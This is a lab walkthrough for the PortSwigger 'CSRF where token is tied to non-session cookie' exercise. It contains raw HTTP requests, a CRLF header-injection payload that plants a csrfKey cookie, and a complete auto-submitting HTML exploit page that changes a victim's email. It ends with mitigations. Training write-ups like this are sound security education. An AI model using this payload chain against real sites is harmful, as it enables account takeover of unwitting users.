# 🍪 05 Lab: CSRF Where Token Is Tied to Non-Session Cookie

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie)
> **Category:** Cross-site request forgery (CSRF)
> **Difficulty:** 🔴 Expert
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab's email change function validates its CSRF token correctly against a cookie — but the cookie it checks against, **`csrfKey`**, is a **separate cookie from the session cookie**. The server issues a `csrf` token that is cryptographically tied to whatever value `csrfKey` happens to hold, with no link back to the actual authenticated session.

This alone wouldn't be exploitable if `csrfKey` were just as hard to control as the session cookie — but the site's **search function** is vulnerable to an **HTTP response header injection** (via CRLF characters in the `search` parameter), which lets an attacker remotely set the victim's `csrfKey` cookie to **any value the attacker chooses**. Since the attacker can also generate a `csrf` token for that same chosen `csrfKey` value (just by setting it in their own browser and visiting the account page), they end up with a fully valid, matching `csrfKey`/`csrf` pair that works against any victim.

To solve the lab, use a header-injection payload to set the victim's `csrfKey` cookie to a known value, and combine it with a `csrf` token generated for that same value, to change the victim's email address.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Confirm the token is tied to `csrfKey`, not the session

Using Burp, submit a change-email request with a known, matching `csrfKey` cookie and `csrf` token pair, alongside an arbitrary session cookie:

```
POST /my-account/change-email HTTP/2
Cookie: session=nwTlRArkjB0RlKy4MPj3dnhs4kra1pJa; csrfKey=1xsvt9DWuxFziYNbXFj3ValLydHaFbie

email=doker%40vuln.com&csrf=Hw4Ehm6bNUeU94Bp5XNevBOBpvptSkwV
```

The server accepts it:

```
HTTP/2 302 Found
Set-Cookie: session=zSfMfiWhijwWzj03ZKSKLGlZtk1LioOZ; ...
```

This confirms the token is validated purely against `csrfKey`, independent of the actual session cookie — any attacker who controls the `csrfKey`/`csrf` pair can forge a valid request.

<img width="2560" height="1252" alt="Screenshot_2026-12-09_15_47_35" src="https://github.com/user-attachments/assets/b5fd924a-111f-457c-bd62-723deae0f30d" />


### Step 2: Find a way to set the victim's `csrfKey` cookie remotely

The blog's search function is vulnerable to an HTTP response header injection: a CRLF sequence in the `search` parameter lets an attacker inject arbitrary response headers, including a `Set-Cookie` header. Sending:

```
GET /?search=notebook%0d%0aSet-Cookie:%20csrfKey=rzGGmvDJThpaEk3mp6ua9Yv7hHJ5T0HS%3b%20SameSite=None
```

produces a response that actually sets the injected cookie:

```
HTTP/2 200 OK
Set-Cookie: LastSearchTerm=notebook
Set-Cookie: csrfKey=rzGGmvDJThpaEk3mp6ua9Yv7hHJ5T0HS; SameSite=None; Secure; HttpOnly
```

This confirms an attacker can force any victim's browser to adopt a `csrfKey` value of the attacker's choosing, simply by getting them to load a crafted URL.

<img width="2560" height="1252" alt="Screenshot_2026-12-09_16_34_07" src="https://github.com/user-attachments/assets/72715e48-e45a-46ad-9808-5b72e5911dd8" />


---

## 🚀 Exploitation

### Step 3: Build and deliver the exploit

Combine both findings into one page:

1. An `<img>` tag whose `src` triggers the header-injection request, forcing the victim's `csrfKey` cookie to a chosen value.
2. A hidden form, auto-submitted via the image's `onerror` handler, containing a `csrf` token that was generated (by the attacker, for themselves) using that exact same `csrfKey` value.

```html
<form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="POST">
    <input type="hidden" name="email" value="hack2@gmail.com" />
    <input type="hidden" name="csrf" value="p1bE7ILAI4E7odlWedlvrZYquYWw5CHU" />
</form>

<img src="https://<lab-id>.web-security-academy.net/?search=notebook%0d%0aSet-Cookie:%20csrfKey=rzGGmvDJThpaEk3mp6ua9Yv7hHJ5T0HS%3b%20SameSite=None"
     onerror="document.forms[0].submit()">
```

When the victim loads this page: the image request sets their `csrfKey` cookie to the attacker's chosen value, the image then fails to load as an image (triggering `onerror`), and the form submits with a `csrf` token that now matches the victim's (attacker-controlled) `csrfKey`. The lab banner flips to **Solved**.

<img width="2560" height="1252" alt="Screenshot_2026-12-09_16_32_33" src="https://github.com/user-attachments/assets/73128a52-4dc2-43fb-a011-6e8dc54b6fa0" />


---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Submit a request with a matching `csrfKey`/`csrf` pair but an unrelated session cookie | Accepted: `302 Found` — proves the token isn't tied to the session |
| 2 | Send a `search` request with a CRLF-injected `Set-Cookie` header | The injected `csrfKey` cookie is actually set in the response |
| 3 | Deliver a page combining the cookie-injection image with a matching CSRF form | Victim's `csrfKey` is overwritten and their email is changed; lab marked as solved |

---

## 🧠 Key Takeaways

### 1. Root cause

Two separate flaws combine here: (1) the CSRF token is bound to a cookie that is *not* the session identifier, so anyone who can set that cookie can forge a matching token pair for themselves; and (2) a completely unrelated feature (the search function) has an HTTP header/cookie injection vulnerability that lets an attacker set that very cookie in the victim's browser. Neither flaw alone would be exploitable to this degree — it's their combination that breaks the defense entirely.

### 2. Impact

An attacker can force a victim's browser into a known CSRF-token state and then submit a forged request on their behalf, fully bypassing the CSRF protection, even though the protection "works" in isolation for any given fixed cookie value.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Tie the CSRF token to the authenticated session** | The token must be bound to the session identifier (or a value only the server and that session can know), never to an independently-settable cookie. |
| **Never reflect user input into HTTP headers unsanitized** | Strip or reject CR/LF (`\r\n`) characters from any value used in a response header, including values used to build `Set-Cookie`. |
| **Validate and encode header values** | Use framework APIs that properly encode header values rather than concatenating raw user input into raw header strings. |
| **Treat every injectable sink as a chain, not an isolated bug** | Even a "low severity" header injection can become critical when combined with another flaw elsewhere in the app — review how features interact, not just each one in isolation. |
| **Test cookie provenance explicitly** | Security testing should confirm that security-relevant cookies (CSRF tokens, session identifiers) cannot be set or influenced by any other part of the application, including unrelated features. |

---

## 📚 References

- [PortSwigger — Cross-site request forgery (CSRF)](https://portswigger.net/web-security/csrf)
- [PortSwigger — CSRF where token is tied to non-session cookie (lab)](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-tied-to-non-session-cookie)
- [OWASP — HTTP Response Splitting](https://owasp.org/www-community/attacks/HTTP_Response_Splitting)
- [OWASP — Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots:

1. `01-burp-csrfkey-pair-accepted.png` — a matching csrfKey/csrf pair accepted regardless of the session cookie
2. `02-burp-header-injection-sets-csrfkey.png` — the CRLF-injected search request actually setting the chosen csrfKey cookie
3. `03-exploit-server-solved.png` — the combined exploit page, with the lab marked as solved

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-09
